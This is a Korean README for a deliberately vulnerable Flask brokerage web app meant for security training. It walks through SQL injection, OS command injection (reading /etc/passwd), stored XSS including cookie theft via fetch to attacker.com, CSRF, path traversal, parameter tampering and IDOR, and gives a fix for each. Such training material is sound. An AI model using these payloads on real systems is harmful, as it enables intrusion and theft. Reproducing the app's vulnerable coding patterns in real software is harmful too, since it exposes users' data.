# StealthVector Capital - 보안 취약점 실습 환경

> **경고:** 이 애플리케이션은 보안 교육 목적으로 **의도적으로 취약하게** 제작되었습니다.  
> 실제 운영 서버에 절대 배포하지 마십시오. 로컬 환경에서만 사용하세요.

가상의 증권사 웹사이트를 통해 7가지 주요 웹 취약점을 직접 재현하고 학습하는 실습 환경입니다.

---

## 목차

1. [환경 요구사항](#환경-요구사항)
2. [설치 및 실행](#설치-및-실행)
3. [기본 계정 정보](#기본-계정-정보)
4. [취약점 재현 방법](#취약점-재현-방법)
   - [1. SQL 인젝션](#1-sql-인젝션)
   - [2. OS 커맨드 인젝션](#2-os-커맨드-인젝션)
   - [3. XSS (Cross-Site Scripting)](#3-xss-cross-site-scripting)
   - [4. CSRF (Cross-Site Request Forgery)](#4-csrf-cross-site-request-forgery)
   - [5. 파일 업로드 / 다운로드 취약점](#5-파일-업로드--다운로드-취약점)
   - [6. 파라미터 변조](#6-파라미터-변조)
   - [7. URL 접근제한 미흡](#7-url-접근제한-미흡)
5. [프로젝트 구조](#프로젝트-구조)

---

## 환경 요구사항

- Python 3.8 이상
- pip (Python 패키지 관리자)

---

## 설치 및 실행

**1. 패키지 설치**

```bash
py -m pip install -r requirements.txt
```

**2. 데이터베이스 초기화** (최초 1회)

```bash
py init_db.py
```

샘플 계정, 주식 종목, 게시글, 파일 데이터가 자동으로 생성됩니다.

**3. 서버 실행**

```bash
py app.py
```

브라우저에서 `http://localhost:5000` 접속

> `py` 명령이 없는 경우 `python` 또는 `python3` 으로 대체하세요.  
> DB 파일(`securities.db`)이 없으면 서버 실행 시 자동으로 초기화됩니다.

---

## 기본 계정 정보

| 아이디 | 비밀번호 | 권한 | 비고 |
|--------|----------|------|------|
| `admin` | `admin1234` | 관리자 | 관리자 페이지 접근 가능 |
| `kim_invest` | `pass1234` | 일반 | 포트폴리오 보유 |
| `lee_trader` | `pass1234` | 일반 | |
| `park_stock` | `pass1234` | 일반 | |

---

## 취약점 재현 방법

힌트 페이지 `http://localhost:5000/vuln-hints` 에서도 확인할 수 있습니다.

---

### 1. SQL 인젝션

**취약 위치:** 로그인 페이지, 게시글 검색

#### 재현 1-A: 로그인 우회

`http://localhost:5000/login` 접속

| 필드 | 입력값 |
|------|--------|
| 아이디 | `' OR '1'='1'--` |
| 비밀번호 | (아무 값) |

로그인에 성공하면 DB의 첫 번째 계정(관리자)으로 인증됩니다.  
실행된 쿼리가 로그인 폼 아래에 표시됩니다.

다른 페이로드:
```
admin'--
' OR 1=1--
" OR "1"="1
```

#### 재현 1-B: UNION 기반 데이터 추출

`http://localhost:5000/search` 접속 후 검색창에 입력:

```sql
' UNION SELECT id,username,password,email,account_number,6,7 FROM users--
```

또는 URL로 직접:

```
http://localhost:5000/search?q=' UNION SELECT id,username,password,email,account_number,6,7 FROM users--
```

검색 결과에 전체 사용자 계정 정보(비밀번호 포함)가 출력됩니다.

**원인:** `f"... WHERE title LIKE '%{keyword}%'"` 형태의 문자열 포맷팅으로 쿼리 생성  
**방어 방법:** Prepared Statement(파라미터화 쿼리) 사용 → `execute("... WHERE title LIKE ?", ('%'+keyword+'%',))`

---

### 2. OS 커맨드 인젝션

**취약 위치:** 네트워크 진단 도구 `http://localhost:5000/tools`

로그인 후 접속, **Ping** 도구 선택

#### 재현 2-A: 명령 추가 실행 (Windows)

| 대상 주소 입력 | 효과 |
|----------------|------|
| `8.8.8.8 & whoami` | 현재 실행 중인 OS 계정 출력 |
| `8.8.8.8 & ipconfig /all` | 네트워크 설정 전체 출력 |
| `8.8.8.8 & type C:\Windows\System32\drivers\etc\hosts` | hosts 파일 내용 출력 |
| `8.8.8.8 & dir C:\Users` | 사용자 디렉터리 목록 출력 |

#### 재현 2-B: 명령 추가 실행 (Linux/Mac)

```
8.8.8.8; id
8.8.8.8 | cat /etc/passwd
8.8.8.8; ls -la /
```

터미널 박스에 ping 결과와 함께 추가 명령의 출력이 표시됩니다.

**원인:** `subprocess.check_output(f"ping -n 4 {target}", shell=True)` — 입력값 미검증  
**방어 방법:** `shell=False` + 리스트 형태로 전달 → `subprocess.check_output(["ping", "-n", "4", target])`

---

### 3. XSS (Cross-Site Scripting)

**취약 위치:** 공지사항 게시글, 댓글

로그인 후 `http://localhost:5000/board/write` 접속

#### 재현 3-A: 쿠키 탈취 (Stored XSS)

**제목:** `XSS 테스트`  
**내용:**
```html
<script>alert(document.cookie)</script>
```

글을 등록한 후 해당 게시글을 열면 쿠키 값이 팝업으로 표시됩니다.

#### 재현 3-B: 페이지 위변조

**내용:**
```html
<h1 style="color:red">이 사이트는 해킹당했습니다</h1>
<script>document.body.style.background='black'</script>
```

#### 재현 3-C: 외부 서버로 쿠키 전송 (실제 공격 시나리오)

```html
<img src=x onerror="fetch('http://attacker.com/?c='+document.cookie)">
```

#### 재현 3-D: 댓글 XSS

게시글 열람 후 댓글 입력창에:
```html
<script>alert('댓글 XSS')</script>
```

**원인:** Jinja2 템플릿에서 `{{ post.content | safe }}` 사용 — HTML 이스케이프 비활성화  
**방어 방법:** `|safe` 제거(기본 이스케이프 적용) 또는 `bleach` 라이브러리로 허용 태그만 필터링

---

### 4. CSRF (Cross-Site Request Forgery)

**취약 위치:** 계좌이체 `http://localhost:5000/transfer`

#### 재현 방법

**사전 준비:**
1. `kim_invest` / `pass1234` 로 로그인
2. 내 계좌번호 확인 (대시보드 또는 내 정보에서 확인)
3. `admin` 계정의 계좌번호 확인 → `/profile?user_id=1`

**공격 실행:**

새 탭(또는 다른 브라우저 탭)에서 아래 URL 접속:

```
http://localhost:5000/csrf_attack?target_account=<공격자계좌>&amount=5000000
```

표시된 "경품 수령하기" 버튼을 클릭하면 **별도의 확인 없이** 이체가 실행됩니다.

> 핵심: 피해자가 StealthVector Capital 세션이 유지된 채로 공격자 페이지를 방문하기만 해도 이체됩니다.

**원인:** POST 요청에 CSRF 토큰 없음, `Referer` 헤더 검증 없음  
**방어 방법:** `Flask-WTF` 사용 또는 세션 기반 CSRF 토큰을 폼에 포함하여 서버에서 검증

---

### 5. 파일 업로드 / 다운로드 취약점

**취약 위치:** 자료실 `http://localhost:5000/files`

#### 재현 5-A: 위험 파일 업로드

로그인 후 자료실 접속, 아래 파일 업로드 시도:

| 파일 종류 | 예시 | 위험도 |
|-----------|------|--------|
| Python 스크립트 | `webshell.py` | 소스 노출 |
| 배치 파일 | `malware.bat` | 실행 가능 |
| PHP 웹쉘 | `shell.php` | 원격 코드 실행 (PHP 서버 시) |
| 실행 파일 | `virus.exe` | 실행 가능 |

확장자 검증이 전혀 없어 모든 형식의 파일이 업로드됩니다.

`webshell.py` 내용 예시:
```python
import os
print(os.listdir('.'))
```

#### 재현 5-B: Path Traversal (디렉터리 탐색)

브라우저 주소창 또는 자료실 내 바로가기 링크:

```
http://localhost:5000/files/download?file=../app.py
http://localhost:5000/files/download?file=../securities.db
http://localhost:5000/files/download?file=../init_db.py
http://localhost:5000/files/download?file=../requirements.txt
```

`../`를 이용해 `uploads/` 폴더 밖의 파일을 다운로드할 수 있습니다.  
`securities.db` 다운로드 시 전체 DB(계정 정보, 잔고, 거래내역 포함)가 탈취됩니다.

**원인:**
- 업로드: 파일 확장자/MIME 타입 미검증
- 다운로드: `os.path.normpath(uploads/ + filename)` — `../` 허용, 경로 제한 없음

**방어 방법:**
- 업로드: 허용 확장자 화이트리스트 + MIME 타입 검사 + 파일명 UUID로 재생성
- 다운로드: `os.path.commonpath()` 로 uploads 폴더 내부인지 검증

---

### 6. 파라미터 변조

**취약 위치:** 주식 거래 `http://localhost:5000/trading`

로그인 후 주식 거래 페이지 접속

#### 재현 6-A: 주가 변조 (헐값에 매수)

1. 아무 종목이나 선택하면 주문 패널에 현재가가 자동 입력됨
2. **F12** → **Elements** 탭 열기
3. `<input name="price" ...>` 필드를 찾아 value를 `1` 로 수정

   ```html
   <!-- 변조 전 -->
   <input type="number" name="price" id="inputPrice" value="156700">
   <!-- 변조 후 -->
   <input type="number" name="price" id="inputPrice" value="1">
   ```

4. 매수 버튼 클릭 → 1원에 주식 매수 성공

또는 **Burp Suite**로 POST 요청 인터셉트 후 `price=1` 로 수정:

```
stock_code=TEC001&quantity=100&price=1&user_id=2&order_type=buy
```

#### 재현 6-B: user_id 변조 (타인 명의 거래)

같은 방법으로 hidden 필드 `user_id` 값을 다른 사용자의 ID로 변경:

```html
<!-- 변조 전 -->
<input type="hidden" name="user_id" id="hiddenUserId" value="2">
<!-- 변조 후 (관리자 ID로 변조) -->
<input type="hidden" name="user_id" id="hiddenUserId" value="1">
```

관리자 계정의 잔고로 거래가 처리됩니다.

**원인:** 서버에서 클라이언트 전송 가격을 실제 DB 시세와 비교하지 않음  
**방어 방법:** 서버에서 종목 코드로 현재가를 직접 조회하여 사용, `user_id`는 세션에서만 참조

---

### 7. URL 접근제한 미흡

**취약 위치:** 관리자 페이지, 내 정보 페이지

#### 재현 7-A: 일반 사용자로 관리자 페이지 접근

`kim_invest` 로 로그인 후 아래 URL 직접 접속:

```
http://localhost:5000/admin
http://localhost:5000/admin/users
```

관리자가 아닌 일반 계정으로도 전체 사용자 목록, 평문 비밀번호, 계좌번호, 잔고를 모두 열람할 수 있습니다.  
`/admin/users`에서 다른 사용자의 잔고를 임의로 수정하거나 계정을 삭제할 수도 있습니다.

#### 재현 7-B: 타인 계정 정보 열람 (IDOR)

로그인 상태에서 `user_id` 파라미터를 변경:

```
http://localhost:5000/profile?user_id=1   → 관리자 계정 정보
http://localhost:5000/profile?user_id=2   → kim_invest 계정 정보
http://localhost:5000/profile?user_id=3   → lee_trader 계정 정보
```

평문 비밀번호, 계좌번호, 잔고, 보유 종목까지 모두 노출됩니다.

**원인:** 로그인 여부(`session['user_id']` 존재)만 확인하고 `is_admin` 권한 또는 본인 여부를 검증하지 않음  
**방어 방법:**
- 관리자 페이지: `if not session.get('is_admin'): abort(403)`
- 프로필 페이지: `if int(user_id) != session['user_id']: abort(403)`

---

## 프로젝트 구조

```
Project/
├── app.py              # Flask 메인 애플리케이션 (전체 라우트)
├── init_db.py          # DB 스키마 생성 + 샘플 데이터 삽입
├── requirements.txt    # 패키지 의존성 (Flask 3.0)
├── securities.db       # SQLite 데이터베이스 (실행 후 생성)
├── static/
│   ├── css/style.css   # 커스텀 다크 테마 (CSS 변수 기반)
│   └── js/main.js      # 주식 거래 AJAX, 티커 애니메이션
├── templates/
│   ├── base.html       # 공통 레이아웃 (네비게이션, 푸터, 시세 티커)
│   ├── index.html      # 메인 홈 (시장 현황, 종목 시세)
│   ├── login.html      # 로그인 (SQL 인젝션 취약)
│   ├── register.html   # 회원가입
│   ├── dashboard.html  # 내 계좌 대시보드
│   ├── trading.html    # 주식 거래 (파라미터 변조 취약)
│   ├── board.html      # 게시판 목록
│   ├── board_write.html# 게시글 작성 (XSS 취약)
│   ├── board_view.html # 게시글 상세 (XSS 출력)
│   ├── search.html     # 검색 결과 (SQL 인젝션 취약)
│   ├── files.html      # 자료실 (파일 업/다운로드 취약)
│   ├── transfer.html   # 계좌이체 (CSRF 취약)
│   ├── csrf_demo.html  # CSRF 공격 시연 페이지
│   ├── tools.html      # 네트워크 진단 (OS 커맨드 인젝션 취약)
│   ├── profile.html    # 내 정보 (URL 접근제한 미흡)
│   ├── hints.html      # 취약점 힌트 가이드
│   └── admin/
│       ├── index.html  # 관리자 대시보드 (URL 접근제한 미흡)
│       └── users.html  # 사용자 관리
└── uploads/            # 업로드 파일 저장 디렉터리
```
